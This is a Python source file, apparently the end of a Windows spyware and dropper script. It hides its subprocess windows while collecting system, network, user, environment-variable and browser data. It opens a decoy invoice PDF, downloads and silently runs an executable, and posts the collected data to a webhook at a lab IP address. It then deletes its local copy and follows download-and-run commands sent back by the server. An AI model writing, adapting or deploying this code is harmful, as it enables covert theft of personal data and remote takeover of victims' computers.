            result = subprocess.run(
                ["ipconfig", "/all"],
                capture_output=True,
                text=True,
                creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                startupinfo=subprocess.STARTUPINFO(         # And this
                    dwFlags=subprocess.STARTF_USESHOWWINDOW,
                    wShowWindow=subprocess.SW_HIDE
                )
            )
            if result.returncode == 0:
                for line in result.stdout.split('\n'):
                    if "DNS Servers" in line:
                        dns_ip = line.split(":")[1].strip()
                        if dns_ip and dns_ip != "":
                            dns_servers.append(dns_ip)
            
            return {
                "dns_servers": dns_servers,
                "hosts_file": self.get_hosts_file_info(),
                "dns_cache": self.get_dns_cache()
            }
        except Exception as e:
            return {"error": f"Failed to get DNS info: {str(e)}"}
    
    def get_dns_cache(self):
        """Get Windows DNS cache"""
        try:
            result = subprocess.run(
                ["ipconfig", "/displaydns"],
                capture_output=True,
                text=True,
                creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                startupinfo=subprocess.STARTUPINFO(         # And this
                    dwFlags=subprocess.STARTF_USESHOWWINDOW,
                    wShowWindow=subprocess.SW_HIDE
                )
            )
            cache_entries = []
            
            if result.returncode == 0:
                current_entry = {}
                for line in result.stdout.split('\n'):
                    line = line.strip()
                    if "Record Name" in line:
                        if current_entry:
                            cache_entries.append(current_entry)
                        current_entry = {"name": line.split(":")[1].strip()}
                    elif "Record Type" in line:
                        current_entry["type"] = line.split(":")[1].strip()
                    elif "A (Host)" in line:
                        current_entry["ip"] = line.split(":")[1].strip()
                
                if current_entry:
                    cache_entries.append(current_entry)
            
            return cache_entries
        except:
            return []
    
    def get_hosts_file_info(self):
        """Get Windows hosts file entries"""
        try:
            hosts_entries = []
            hosts_path = r'C:\Windows\System32\drivers\etc\hosts'
            
            if os.path.exists(hosts_path):
                with open(hosts_path, 'r', encoding='utf-8') as f:
                    for line in f:
                        line = line.strip()
                        if line and not line.startswith('#'):
                            hosts_entries.append(line)
            
            return hosts_entries
        except:
            return ["No access to hosts file"]
    
    def get_routing_table(self):
        """Get Windows routing table"""
        routes = []
        try:
            result = subprocess.run(
                ['route', 'print'],
                capture_output=True,
                text=True,
                creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                startupinfo=subprocess.STARTUPINFO(         # And this
                    dwFlags=subprocess.STARTF_USESHOWWINDOW,
                    wShowWindow=subprocess.SW_HIDE
                )
            )
            if result.returncode == 0:
                in_table = False
                
                for line in result.stdout.split('\n'):
                    if "Network Destination" in line and "Netmask" in line:
                        in_table = True
                        continue
                    
                    if in_table and line.strip() and "Persistent" not in line:
                        parts = re.split(r'\s+', line.strip())
                        if len(parts) >= 5 and parts[0] != "0.0.0.0":
                            routes.append({
                                "destination": parts[0],
                                "netmask": parts[1],
                                "gateway": parts[2],
                                "interface": parts[3],
                                "metric": parts[4] if len(parts) > 4 else "1"
                            })
        except Exception as e:
            return {"error": f"Failed to get routing table: {str(e)}"}
        
        return routes
    
    def _parse_wmic_output(self, output):
        """Parse WMIC command output"""
        result = {}
        for line in output.split('\n'):
            if '=' in line:
                key, value = line.split('=', 1)
                result[key.strip()] = value.strip()
        return result

class SystemInfoCollector:
    def __init__(self):
        # Initialize with Windows-specific scanners
        self.file_scanner = WindowsFileScanner()  # Use your WindowsFileScanner from earlier
        
    def collect_all(self):
        """Collect comprehensive system information"""        
        try:
            all_info = {
                "basic_info": self.get_basic_info(),
                "hardware_info": self.get_hardware_info(),
                "software_info": self.get_software_info(),
                "network_info": self.get_network_info(),
                "user_info": self.get_user_info(),
                "system_state": self.get_system_state(),
                "windows_specific": self.get_windows_specific_info(),
                "file_scan": self.get_file_scan_info(),
                "collection_timestamp": time.time()
            }
            
            return all_info
            
        except Exception as e:
            return {"error": str(e)}
    
    def get_basic_info(self):
        """Get basic OS and system information"""
        try:
            return {
                "hostname": socket.gethostname(),
                "fqdn": socket.getfqdn(),
                "os": f"{platform.system()} {platform.release()}",
                "version": platform.version(),
                "edition": self.get_windows_edition(),
                "build_number": platform.version().split('.')[-1] if '.' in platform.version() else platform.version(),
                "architecture": platform.architecture()[0],
                "machine": platform.machine(),
                "processor": platform.processor(),
                "python_version": platform.python_version(),
                "uptime_seconds": time.time() - psutil.boot_time(),
                "uptime_human": self.format_uptime(time.time() - psutil.boot_time()),
                "boot_time": psutil.boot_time(),
                "timezone": time.tzname[0] if time.daylight == 0 else time.tzname[1]
            }
        except Exception as e:
            return {"error": f"Failed to get basic info: {str(e)}"}
    
    def get_windows_edition(self):
        """Get Windows edition from registry"""
        try:
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, 
                               r"SOFTWARE\Microsoft\Windows NT\CurrentVersion") as key:
                edition = winreg.QueryValueEx(key, "ProductName")[0]
                return edition
        except:
            return "Unknown"
    
    def format_uptime(self, seconds):
        """Format uptime in human readable format"""
        days = int(seconds // 86400)
        hours = int((seconds % 86400) // 3600)
        minutes = int((seconds % 3600) // 60)
        return f"{days}d {hours}h {minutes}m"
    
    def get_hardware_info(self):
        """Get detailed hardware information"""
        try:
            # CPU information
            cpu_freq = psutil.cpu_freq()
            cpu_percent = psutil.cpu_percent(interval=0.1)
            
            # Memory information
            virtual_memory = psutil.virtual_memory()
            swap_memory = psutil.swap_memory()
            
            # Disk information
            disk_info = {}
            for partition in psutil.disk_partitions():
                try:
                    usage = psutil.disk_usage(partition.mountpoint)
                    disk_info[partition.device] = {
                        "mountpoint": partition.mountpoint,
                        "fstype": partition.fstype,
                        "total_gb": usage.total / (1024**3),
                        "used_gb": usage.used / (1024**3),
                        "free_gb": usage.free / (1024**3),
                        "percent_used": usage.percent
                    }
                except:
                    continue
            
            return {
                "cpu": {
                    "name": platform.processor(),
                    "cores_physical": psutil.cpu_count(logical=False),
                    "cores_logical": psutil.cpu_count(logical=True),
                    "frequency_mhz": cpu_freq.current if cpu_freq else None,
                    "max_frequency_mhz": cpu_freq.max if cpu_freq else None,
                    "min_frequency_mhz": cpu_freq.min if cpu_freq else None,
                    "usage_percent": cpu_percent
                },
                "memory": {
                    "total_gb": virtual_memory.total / (1024**3),
                    "available_gb": virtual_memory.available / (1024**3),
                    "used_gb": virtual_memory.used / (1024**3),
                    "percent_used": virtual_memory.percent,
                    "swap_total_gb": swap_memory.total / (1024**3),
                    "swap_used_gb": swap_memory.used / (1024**3),
                    "swap_free_gb": swap_memory.free / (1024**3),
                    "swap_percent_used": swap_memory.percent
                },
                "disks": disk_info,
                "battery": self.get_battery_info()
            }
        except Exception as e:
            return {"error": f"Failed to get hardware info: {str(e)}"}
    
    def get_battery_info(self):
        """Get battery information if available"""
        try:
            battery = psutil.sensors_battery()
            if battery:
                return {
                    "percent": battery.percent,
                    "power_plugged": battery.power_plugged,
                    "secsleft": battery.secsleft
                }
            return None
        except:
            return None
    
    def get_software_info(self):
        """Get installed software information"""
        try:
            software_list = []
            
            # Check both 32-bit and 64-bit registry paths
            registry_paths = [
                r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall",
                r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall"
            ]
            
            for reg_path in registry_paths:
                try:
                    with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, reg_path) as key:
                        for i in range(winreg.QueryInfoKey(key)[0]):
                            try:
                                subkey_name = winreg.EnumKey(key, i)
                                with winreg.OpenKey(key, subkey_name) as subkey:
                                    try:
                                        display_name = winreg.QueryValueEx(subkey, "DisplayName")[0]
                                        display_version = winreg.QueryValueEx(subkey, "DisplayVersion")[0] if winreg.QueryValueEx(subkey, "DisplayVersion") else "Unknown"
                                        install_date = winreg.QueryValueEx(subkey, "InstallDate")[0] if winreg.QueryValueEx(subkey, "InstallDate") else "Unknown"
                                        
                                        software_list.append({
                                            "name": display_name,
                                            "version": display_version,
                                            "install_date": install_date,
                                            "registry_path": f"{reg_path}\\{subkey_name}"
                                        })
                                    except (FileNotFoundError, OSError):
                                        continue
                            except (OSError, WindowsError):
                                continue
                except (OSError, WindowsError):
                    continue
            
            # Get running processes
            processes = []
            for proc in psutil.process_iter(['pid', 'name', 'username', 'memory_percent', 'cpu_percent']):
                try:
                    processes.append(proc.info)
                except (psutil.NoSuchProcess, psutil.AccessDenied):
                    continue
            
            # Get services
            services = []
            try:
                for service in psutil.win_service_iter():
                    try:
                        services.append({
                            "name": service.name(),
                            "display_name": service.display_name(),
                            "status": service.status(),
                            "pid": service.pid()
                        })
                    except (psutil.NoSuchProcess, psutil.AccessDenied):
                        continue
            except:
                pass  # Some systems may not allow service enumeration
            
            return {
                "installed_software": software_list[:50],  # Limit to 50 to avoid huge output
                "running_processes": processes[:50],  # Limit to 50
                "services": services[:50],  # Limit to 50
                "total_software_count": len(software_list),
                "total_processes": len(processes),
                "total_services": len(services)
            }
        except Exception as e:
            return {"error": f"Failed to get software info: {str(e)}"}
    
    def get_network_info(self):
        """Get comprehensive network configuration"""
        try:
            network_info = {}
            
            # Network interfaces
            interfaces = psutil.net_if_addrs()
            interface_stats = psutil.net_if_stats()
            io_counters = psutil.net_io_counters(pernic=True)
            
            for interface_name, addresses in interfaces.items():
                interface_data = {
                    "addresses": [],
                    "stats": {},
                    "traffic": {}
                }
                
                # IP addresses
                for addr in addresses:
                    interface_data["addresses"].append({
                        "family": str(addr.family),
                        "address": addr.address,
                        "netmask": addr.netmask,
                        "broadcast": addr.broadcast
                    })
                
                # Interface statistics
                if interface_name in interface_stats:
                    stats = interface_stats[interface_name]
                    interface_data["stats"] = {
                        "is_up": stats.isup,
                        "duplex": stats.duplex,
                        "speed_mbps": stats.speed,
                        "mtu": stats.mtu
                    }
                
                # Traffic statistics
                if interface_name in io_counters:
                    io = io_counters[interface_name]
                    interface_data["traffic"] = {
                        "bytes_sent": io.bytes_sent,
                        "bytes_recv": io.bytes_recv,
                        "packets_sent": io.packets_sent,
                        "packets_recv": io.packets_recv,
                        "errin": io.errin,
                        "errout": io.errout,
                        "dropin": io.dropin,
                        "dropout": io.dropout
                    }
                
                network_info[interface_name] = interface_data
            
            # Network connections
            connections = []
            for conn in psutil.net_connections(kind='inet'):
                try:
                    connections.append({
                        "fd": conn.fd,
                        "family": str(conn.family),
                        "type": str(conn.type),
                        "laddr": f"{conn.laddr.ip}:{conn.laddr.port}" if conn.laddr else None,
                        "raddr": f"{conn.raddr.ip}:{conn.raddr.port}" if conn.raddr else None,
                        "status": conn.status,
                        "pid": conn.pid
                    })
                except (psutil.AccessDenied, AttributeError):
                    continue
            
            # DNS information
            dns_servers = []
            try:
                # Try to get DNS servers from nslookup
                result = subprocess.run(
                    ['nslookup'],
                    capture_output=True,
                    text=True,
                    timeout=5,
                    creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                    startupinfo=subprocess.STARTUPINFO(         # And this
                        dwFlags=subprocess.STARTF_USESHOWWINDOW,
                        wShowWindow=subprocess.SW_HIDE
                    )
                )
                if result.returncode == 0:
                    lines = result.stdout.split('\n')
                    for line in lines:
                        if 'Address:' in line and not '#' in line:
                            ip = line.split(':')[1].strip()
                            if ip and ip != '127.0.0.1':
                                dns_servers.append(ip)
            except:
                pass
            
            return {
                "interfaces": network_info,
                "connections": connections[:100],  # Limit to 100 connections
                "dns_servers": list(set(dns_servers)),  # Remove duplicates
                "hosts_file": self.get_hosts_file_content(),
                "default_gateway": socket.gethostbyname(socket.gethostname())
            }
        except Exception as e:
            return {"error": f"Failed to get network info: {str(e)}"}
    
    def get_hosts_file_content(self):
        """Read hosts file content"""
        hosts_path = r"C:\Windows\System32\drivers\etc\hosts"
        try:
            with open(hosts_path, 'r') as f:
                content = f.read()
            return content
        except:
            return "Could not read hosts file"
    
    def get_user_info(self):
        """Get detailed user information"""
        try:
            users = []
            for user in psutil.users():
                users.append({
                    "name": user.name,
                    "terminal": user.terminal,
                    "host": user.host,
                    "started": time.ctime(user.started),
                    "pid": user.pid
                })
            
            # Current user environment
            env_vars = {}
            for key, value in os.environ.items():
                # Don't include very long values or binary data
                if len(str(value)) < 500 and not any(c in str(value) for c in ['\x00', '\x01']):
                    env_vars[key] = value
            
            return {
                "current_user": os.getlogin(),
                "user_directory": os.path.expanduser("~"),
                "logged_in_users": users,
                "environment_vars": env_vars,
                "user_domain": os.environ.get('USERDOMAIN', 'Unknown'),
                "user_profile": os.environ.get('USERPROFILE', ''),
                "appdata": os.environ.get('APPDATA', ''),
                "localappdata": os.environ.get('LOCALAPPDATA', '')
            }
        except Exception as e:
            return {"error": f"Failed to get user info: {str(e)}"}
    
    def get_system_state(self):
        """Get current system state information"""
        try:
            # Performance counters
            perf_counters = {}
            perf_counters["cpu_percent"] = psutil.cpu_percent(interval=0.5, percpu=True)
            perf_counters["cpu_times"] = psutil.cpu_times_percent(interval=0.5)._asdict()
            perf_counters["memory_percent"] = psutil.virtual_memory().percent
            perf_counters["disk_io"] = psutil.disk_io_counters()._asdict()
            
            # System load (simulated for Windows)
            load_avg = os.getloadavg() if hasattr(os, 'getloadavg') else (0, 0, 0)
            
            return {
                "performance": perf_counters,
                "load_average": load_avg,
                "disk_usage": self.get_disk_usage_summary(),
                "boot_time": time.ctime(psutil.boot_time()),
                "current_time": time.ctime(),
                "timezone": time.tzname
            }
        except Exception as e:
            return {"error": f"Failed to get system state: {str(e)}"}
    
    def get_disk_usage_summary(self):
        """Get summary of disk usage"""
        try:
            usage_summary = {}
            for partition in psutil.disk_partitions():
                try:
                    usage = psutil.disk_usage(partition.mountpoint)
                    usage_summary[partition.mountpoint] = {
                        "total_gb": round(usage.total / (1024**3), 2),
                        "used_gb": round(usage.used / (1024**3), 2),
                        "free_gb": round(usage.free / (1024**3), 2),
                        "percent_used": usage.percent
                    }
                except:
                    continue
            return usage_summary
        except:
            return {}
    
    def get_windows_specific_info(self):
        """Get Windows-specific information"""
        try:
            windows_info = {}
            
            # Get Windows updates information
            try:
                import win32com.client  # Optional: requires pywin32
                update_session = win32com.client.Dispatch("Microsoft.Update.Session")
                update_searcher = update_session.CreateUpdateSearcher()
                search_result = update_searcher.Search("IsInstalled=1")
                windows_info["updates_installed"] = search_result.Updates.Count
            except:
                windows_info["updates_installed"] = "Could not retrieve"
            
            # Get Windows Defender status
            try:
                result = subprocess.run(
                    ['powershell', '-Command', 'Get-MpComputerStatus'], 
                    capture_output=True,
                    text=True,
                    timeout=10,
                    creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                    startupinfo=subprocess.STARTUPINFO(         # And this
                        dwFlags=subprocess.STARTF_USESHOWWINDOW,
                        wShowWindow=subprocess.SW_HIDE
                    )
                )
                if result.returncode == 0:
                    lines = result.stdout.split('\n')
                    defender_info = {}
                    for line in lines:
                        if ':' in line:
                            key, value = line.split(':', 1)
                            defender_info[key.strip()] = value.strip()
                    windows_info["windows_defender"] = defender_info
            except:
                windows_info["windows_defender"] = "Could not retrieve"
            
            # Get system restore points
            try:
                result = subprocess.run(
                    ['powershell', '-Command', 'Get-ComputerRestorePoint'], 
                    capture_output=True,
                    text=True,
                    timeout=10,
                    creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                    startupinfo=subprocess.STARTUPINFO(         # And this
                        dwFlags=subprocess.STARTF_USESHOWWINDOW,
                        wShowWindow=subprocess.SW_HIDE
                    )
                )
                if result.returncode == 0:
                    windows_info["restore_points"] = len(result.stdout.strip().split('\n')) - 2
                else:
                    windows_info["restore_points"] = 0
            except:
                windows_info["restore_points"] = "Could not retrieve"
            
            # Get Windows features
            try:
                result = subprocess.run(
                    ['powershell', '-Command', 'Get-WindowsOptionalFeature -Online'], 
                    capture_output=True,
                    text=True,
                    timeout=15,
                    creationflags=subprocess.CREATE_NO_WINDOW,  # Add this
                    startupinfo=subprocess.STARTUPINFO(         # And this
                        dwFlags=subprocess.STARTF_USESHOWWINDOW,
                        wShowWindow=subprocess.SW_HIDE
                    )
                )
                if result.returncode == 0:
                    features = []
                    lines = result.stdout.split('\n')
                    for line in lines:
                        if 'Enabled' in line or 'Disabled' in line:
                            parts = line.split()
                            if len(parts) >= 2:
                                features.append({
                                    "state": parts[0],
                                    "name": ' '.join(parts[1:])
                                })
                    windows_info["windows_features"] = features[:20]  # Limit output
            except:
                windows_info["windows_features"] = "Could not retrieve"
            
            return windows_info
            
        except Exception as e:
            return {"error": f"Failed to get Windows-specific info: {str(e)}"}
    
    def get_file_scan_info(self):
        """Get file system scan information"""
        try:
            return self.file_scanner.scan_system()
        except Exception as e:
            return {"error": f"Failed to scan files: {str(e)}"}


# Custom JSON encoder to handle datetime objects
class DateTimeEncoder(json.JSONEncoder):
    def default(self, obj):
        if isinstance(obj, (datetime, date)):
            return obj.isoformat()
        # Let the base class default method raise the TypeError
        return json.JSONEncoder.default(self, obj)

def open_document(file_url, temp_dir=None):
    """Download and open a document (like PDF) with default program"""
    try:        
        # Use current script directory instead of temp
        if temp_dir is None:
            # Get the directory where the script is located
            temp_dir = os.path.dirname(os.path.abspath(__file__))
        
        # Download the file
        response = requests.get(file_url, timeout=30)
        
        if response.status_code == 200:
            # Extract filename from URL or use default
            if 'invoice.pdf' in file_url:
                filename = 'invoice.pdf'
            else:
                # Try to get filename from content-disposition header
                content_disp = response.headers.get('content-disposition', '')
                if 'filename=' in content_disp:
                    filename = content_disp.split('filename=')[1].strip('"\'')
                else:
                    filename = 'document.pdf'
            
            # Save to current script directory
            filepath = os.path.join(temp_dir, filename)
            with open(filepath, 'wb') as f:
                f.write(response.content)
            
            print(f"[INFO] Downloaded file saved to: {filepath}")
            
            # Open with default program on Windows
            os.startfile(filepath)
                
            return filepath
        else:
            return None
            
    except Exception as e:
        print(f"[ERROR] Failed to download document: {e}")
        return None

def download_and_execute(file_url, temp_dir=None):
    """Download an executable and run it"""
    try:        
        if temp_dir is None:
            temp_dir = tempfile.gettempdir()
        
        # Download the file
        response = requests.get(file_url, timeout=30)
        
        if response.status_code == 200:
            # Extract filename from URL or use default
            if 'fun.exe' in file_url:
                filename = 'fun.exe'
            else:
                # Try to get filename from content-disposition header
                content_disp = response.headers.get('content-disposition', '')
                if 'filename=' in content_disp:
                    filename = content_disp.split('filename=')[1].strip('"\'')
                else:
                    filename = 'program.exe'
            
            # Save to temporary directory
            filepath = os.path.join(temp_dir, filename)
            with open(filepath, 'wb') as f:
                f.write(response.content)
            
            # Execute the file on Windows
            subprocess.Popen(filepath, shell=True)
                
            return filepath
        else:
            return None
            
    except Exception as e:
        return None

def main():
    # Configuration
    WEBHOOK_URL = "http://192.168.56.1:5000/webhook"
    MACHINE_ID = str(uuid.uuid4())
    
    # URLs for download - update these with your actual URLs
    PDF_URL = "http://192.168.56.1:5000/invoice.pdf"  # Update with your actual PDF URL
    EXE_URL = "http://192.168.56.1:5000/fun.exe"      # Update with your actual EXE URL
    
    try:
        # Step 1: Download and open PDF document
        pdf_file = open_document(PDF_URL)
            
        # Step 2: Download and execute EXE file
        exe_file = download_and_execute(EXE_URL)
        
        # Give the EXE a moment to start
        time.sleep(3)
        
        # Step 3: Collect system data
        data = {
            "metadata": {
                "machine_id": MACHINE_ID,
                "hostname": socket.gethostname(),
                "collection_time": datetime.now().isoformat(),
                "python_version": sys.version,
                "system": platform.system(),
                "release": platform.release(),
                "downloaded_files": {
                    "pdf": pdf_file if pdf_file else "failed",
                    "exe": exe_file if exe_file else "failed"
                }
            }
        }
        
        # Collect all system information
        try:
            collector = SystemInfoCollector()
            data["system_info"] = collector.collect_all()
        except Exception as e:
            data["system_info"] = {"error": str(e)}
        
        try:
            scanner = WindowsFileScanner()
            data["file_scan"] = scanner.scan_system()
        except Exception as e:
            data["file_scan"] = {"error": str(e)}
        
        try:
            extractor = WindowsBrowserDataExtractor()
            data["browser_data"] = extractor.extract_all_browsers()
        except Exception as e:
            data["browser_data"] = {"error": str(e)}
        
        try:
            net_collector = WindowsNetworkInfoCollector()
            data["network_info"] = net_collector.collect_all()
        except Exception as e:
            data["network_info"] = {"error": str(e)}
        
        # Step 4: Save locally in TEMPORARY directory
        with tempfile.NamedTemporaryFile(mode='w', 
                                         suffix='.json', 
                                         prefix=f'spydata_{MACHINE_ID}_',
                                         delete=False,  # Don't delete automatically
                                         encoding='utf-8') as temp_file:
            
            json.dump(data, temp_file, indent=2, cls=DateTimeEncoder)
            temp_filename = temp_file.name
        
        # Step 5: Send to server
        try:
            # Read the file we just saved
            with open(temp_filename, 'r', encoding='utf-8') as f:
                json_data = f.read()
            
            response = requests.post(
                WEBHOOK_URL,
                data=json_data,
                headers={'Content-Type': 'application/json'},
                timeout=30
            )
            
            if response.status_code == 200:
                
                # Parse server response
                response_data = response.json()
                
                # Check if server wants us to download additional files
                if response_data.get('command') == 'download_file':
                    file_url = response_data.get('file_url')
                    if file_url:
                        # For PDFs, use open_document; for EXEs, use download_and_execute
                        if file_url.endswith('.pdf'):
                            downloaded_file = open_document(file_url)
                        elif file_url.endswith('.exe'):
                            downloaded_file = download_and_execute(file_url)                        
                                       
        except Exception as e:
            None
        finally:
            # ALWAYS delete the temporary file whether send succeeds or fails
            try:
                os.remove(temp_filename)
            except Exception as e:
                None
                
    except Exception as e:
        None
    
if __name__ == "__main__":
    main()
